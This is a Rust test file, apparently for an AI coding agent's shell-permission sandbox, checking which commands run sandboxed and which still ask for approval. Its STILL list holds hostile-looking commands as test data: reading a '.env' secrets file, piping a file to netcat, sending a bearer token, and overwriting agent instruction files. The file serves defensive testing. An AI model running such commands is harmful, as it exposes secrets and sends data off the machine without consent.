use super::asks::write;
use super::look::committed;
use super::*;

const PAGE: &str = "https://files.example/listing/alpha-beta-gamma";

const LOCAL: &[&str] = &[
    "cat @/a.js",
    "cat @/a.js 2>/dev/null | head -40",
    "grep -n made @/a.js",
    "grep -o 'made[a-z]*' @/a.js | sort -u",
    "head -c 200 @/a.js; echo",
    "file @/a.js @/b.js",
    "wc -c @/a.js",
    "xxd @/a.js | head -5",
    "gunzip -c @/a.gz > @/a.txt",
    "mkdir -p @/out/pages",
    "ps aux | grep made-up-server-name",
    "python3 -c \"print(open('@/a.js').read()[:80])\"",
    "python3 - <<'E'\nprint(open('@/a.js').read())\nE",
    "python3 <<'E'\nimport json\nprint(json.load(open('@/a.js')))\nE",
    "for f in a b; do python3 -c \"print(open('@/$f.js').read())\"; done",
    "for f in @/*.js; do echo \"== $f\"; head -c 80 \"$f\"; done",
];

const FETCHES: &[&str] = &[
    "curl -s # > @/a.js; wc -c @/a.js; file @/a.js; head -c 200 @/a.js",
    "curl -s # -o @/a.gz && gunzip -c @/a.gz | head -c 300",
    "curl -s # -o @/a.gz; gunzip -c @/a.gz > @/a.txt; strings @/a.txt | head",
    "## it's the page\ncurl -s # 2>/dev/null | head -20",
    "cd @ && curl -s # -o a.js 2>/dev/null; ls -la",
    "echo \"=== a ===\"; curl -s #; echo \"=== b ===\"; curl -s #/b 2>/dev/null",
    "for p in products branches; do curl -s -o /dev/null -w \"%{http_code}\\n\" \"#/$p\"; done",
    "for p in a b; do echo \"== $p\"; curl -s #/$p 2>/dev/null | head -c 100; done",
    "mkdir -p @/out && curl -s # -o @/out/a.html && grep -c made @/out/a.html",
    "curl -s # -o @/a.json; jq '.items' @/a.json; sed -n '1,20p' @/a.json | cut -c1-80",
];

const STILL: &[&str] = &[
    "curl -s -X POST #",
    "curl -s -d a=b #",
    "curl -s -H \"Authorization: Bearer $TOKEN\" #",
    "curl -s # -o CLAUDE.md",
    "curl -s # -o ../a.js",
    "curl -s #; cat @/.env",
    "curl -s # | python3 -c 'print(1)'",
    "make && curl -s #",
    "for u in $(cat @/a.js); do curl -s $u; done",
    "for p in a b; do curl -s #/$p; make; done",
    "while sleep 5; do curl -s #; done",
    "brew install made-up-server-name",
    "npm install -g made-up-server-name",
    "npm ci --prefix @/app",
    "git clone #",
    "adb connect made-up-server-name:5555",
    "pgrep -f made-up-server-name | xargs kill -0",
    "kill -0 $(pgrep -f made-up-server-name)",
    "cat @/a.js | nc made-up-server-name 80",
    "http #",
    "cat @/.env",
];

struct Session {
    run: Run,
    temp: tempfile::TempDir,
}

fn session() -> Session {
    let mut run = committed(&[("notes.txt", "x"), (".gitignore", "spill\n")]);
    let temp = tempfile::tempdir().unwrap();
    let at = temp.path().canonicalize().unwrap();
    for name in ["a.js", "b.js", "a.gz", ".env"] {
        std::fs::write(at.join(name), "made up\n").unwrap();
    }
    write(&run, "spill/one.txt", "x");
    let place = Place::new(run.folder.path(), &[], std::slice::from_ref(&at), None);
    run.reach(true, place);
    let seen = format!("saved in {}/ from {PAGE}\n", at.display());
    run.permissions.observe_from("Bash", &seen);
    run.permissions
        .observe_from("Bash", "4242 made-up-server-name --port 80\n");
    Session { run, temp }
}

impl Session {
    fn asks(&mut self, shape: &str, field: &str) -> bool {
        let at = self.temp.path().canonicalize().unwrap();
        let command = shape
            .replace("##", "\u{1}")
            .replace('#', PAGE)
            .replace('\u{1}', "#")
            .replace('@', &at.display().to_string());
        let input = json!({"command": command, field: true});
        let detail = input.to_string();
        let request = Request {
            class: Class::Shell,
            tool: "Bash",
            detail: &detail,
            grant: format!("Bash:{command}"),
        };
        let run = &mut self.run;
        let (reviews, asked) = (run.reviewer.quoted().len(), run.asked.count());
        let none = Masker::none();
        let tried = run
            .permissions
            .try_sandbox(&request, &input, &none, &mut |_, _, _| {});
        if tried.is_some() {
            assert_eq!(run.reviewer.quoted()[reviews..], [true], "{command}");
            assert_eq!(run.asked.count(), asked, "{command}");
            return false;
        }
        let access = if field == "network" {
            Access::Networked
        } else {
            Access::Shell { sandboxed: false }
        };
        let held = run.call(access, Class::Shell, "Bash", input);
        assert_eq!(held.is_some(), run.asked.count() > asked, "{command}");
        held.is_some()
    }
}

fn asking(shapes: &[&'static str], field: &str) -> Vec<&'static str> {
    let mut session = session();
    let asks = |shape: &&&'static str| session.asks(shape, field);
    shapes.iter().filter(asks).copied().collect()
}

#[test]
fn a_look_at_a_file_outside_the_sandbox_is_done_inside_it() {
    for field in ["network", "unsandboxed"] {
        assert_eq!(asking(LOCAL, field), [""; 0], "{field}");
    }
}

#[test]
fn a_longer_fetch_goes_to_the_reviewer() {
    for field in ["network", "unsandboxed"] {
        assert_eq!(asking(FETCHES, field), [""; 0], "{field}");
    }
}

#[test]
fn what_should_ask_still_asks() {
    for field in ["network", "unsandboxed"] {
        assert_eq!(asking(STILL, field), STILL, "{field}");
    }
}

#[test]
fn of_the_shapes_people_were_asked_about_only_the_right_ones_ask() {
    let shapes = [LOCAL, FETCHES, STILL].concat();
    let count = asking(&shapes, "unsandboxed").len();
    assert_eq!((count, shapes.len()), (21, 47));
}
